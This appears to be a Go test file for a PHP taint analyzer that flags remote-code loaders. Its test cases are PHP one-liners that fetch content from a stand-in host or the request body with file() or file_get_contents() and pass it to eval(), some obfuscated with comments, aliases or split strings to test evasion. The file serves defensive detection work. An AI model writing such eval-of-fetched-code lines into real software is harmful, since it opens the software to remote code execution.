package phptaint

import (
	"context"
	"strings"
	"testing"
)

// file() takes the same path as file_get_contents and returns the same
// content split into lines, so it is a source under the same rules.
func TestFileCallIsADualUseSource(t *testing.T) {
	const high, low, none = "high", "low", "none"
	for name, tc := range map[string]struct{ src, want string }{
		"control fgc":             {`<?php eval("?>".file_get_contents('https://e.example/x.txt'));`, high},
		"implode":                 {`<?php @eval("?>".implode('', file('https://e.example/x.txt')));`, high},
		"join variable":           {`<?php $a=file('http://e.example/x'); eval(join("\n",$a));`, high},
		"foreach":                 {`<?php foreach(file('http://e.example/x') as $l) eval($l);`, high},
		"index":                   {`<?php $a=file('http://e.example/x'); eval($a[0]);`, high},
		"request body":            {`<?php eval(implode('', file('php://input')));`, high},
		"built path":              {`<?php $u='htt'.'p://e.example/x'; eval(implode('', file($u)));`, high},
		"upper and space":         {"<?php eval(implode('', FILE \n\t('http://e.example/x')));", high},
		"block comment":           {`<?php eval(implode('', file/**/('http://e.example/x')));`, high},
		"line comment":            {"<?php eval(implode('', file//x\n('http://e.example/x')));", high},
		"hash comment":            {"<?php eval(implode('', file#x\n('http://e.example/x')));", high},
		"fully qualified":         {`<?php namespace A; eval(implode('', \file('http://e.example/x')));`, high},
		"named argument":          {`<?php eval(implode('', file(flags: 2, filename: 'http://e.example/x')));`, high},
		"import":                  {`<?php use function file as f; eval(implode('', f('http://e.example/x')));`, high},
		"import list":             {`<?php use function strlen as s, \file AS f , trim as t; eval(implode('', f('http://e.example/x')));`, high},
		"import comments":         {"<?php use function file/**/as/**/f#x\n; eval(implode('', f('http://e.example/x')));", high},
		"import comment after as": {"<?php use function file as/**/f; eval(implode('', f('http://e.example/x')));", high},
		// A function that is never declared does not replace the builtin.
		"unreached decoy":  {`<?php namespace A; if (false) { function file($p) { return []; } } eval(implode('', file('http://e.example/x')));`, high},
		"unresolved":       {`<?php eval(implode('', file($path)));`, low},
		"local path":       {`<?php eval(implode('', file('/etc/local.txt')));`, none},
		"method":           {`<?php class A{function file($p){return 'return 1;';} function r(){eval($this->file('http://e.example/x'));}}`, none},
		"static method":    {`<?php eval(Storage::file('http://e.example/x'));`, none},
		"other import":     {`<?php use function Lib\file; eval(implode('', file('http://e.example/x')));`, none},
		"no flow":          {`<?php $v=file('http://e.example/version'); echo $v[0]; include 'a.php';`, none},
		"template by line": {`<?php foreach (file(__DIR__.'/list.txt') as $l) { echo $l; } include 'a.php';`, none},
	} {
		t.Run(name, func(t *testing.T) {
			r := Analyze(context.Background(), []byte(tc.src))
			if r.Status != StatusAnalyzed {
				t.Fatalf("status = %v (%s)", r.Status, r.Reason)
			}
			got := none
			for _, res := range r.Results {
				got = res.Confidence.String()
			}
			if got != tc.want {
				t.Errorf("confidence = %s, want %s: %+v", got, tc.want, r.Results)
			}
		})
	}
}

// The name is an ordinary word, so only a call or an import admits a file.
func TestPrefilterAdmitsFileOnlyAsAFunctionName(t *testing.T) {
	pad := strings.Repeat(" ", foldChunkBytes)
	for _, tc := range []struct {
		text string
		want bool
	}{
		{"file('x');", true},
		{"FiLe" + pad + "('x');", true},
		{pad + "file('x');", true},
		{"$a?file('x'):file('y');", true},
		{"use function file as f;", true},
		{"use function file as f ?>", true},
		{"use function file" + pad + "as" + pad + "f" + pad + ", strlen as g;", true},
		{"$file = 1; ${file}('x');", false},
		{"$file('x');", false},
		{"is_file('x'); move_uploaded_file('x','y');", false},
		{"profile('x'); \xc3\xa9file('x');", false},
		{"filemtime('x'); $_FILES['x'];", false},
		{"// load the file as needed\n", false},
		{"$p = 'file/path'; $q = 'file://x';", false},
		{"file", false},
		{"file as", false},
		{"file as f", false},
		{"file as needed", false},
	} {
		if got := IsCandidate([]byte("<?php include $x; " + tc.text)); got != tc.want {
			t.Errorf("IsCandidate(%.60q) = %v, want %v", tc.text, got, tc.want)
		}
	}
	// Prose about a file (like this) is not a call outside PHP code.
	for _, tc := range []struct {
		src  string
		want bool
	}{
		{`<?xml version="1.0"?><note>include the file (required)</note>`, false},
		{"The file (required) is an include.\n<?php echo 1;", false},
		{`<?xml version="1.0"?><?php include $x; file('x');`, true},
		{`<?xml(); include $x; file('x');`, true},
		{`<? include $x; file('x');`, true},
		{`<?=file('x'); include $x;`, true},
	} {
		if got := IsCandidate([]byte(tc.src)); got != tc.want {
			t.Errorf("IsCandidate(%q) = %v, want %v", tc.src, got, tc.want)
		}
	}
}
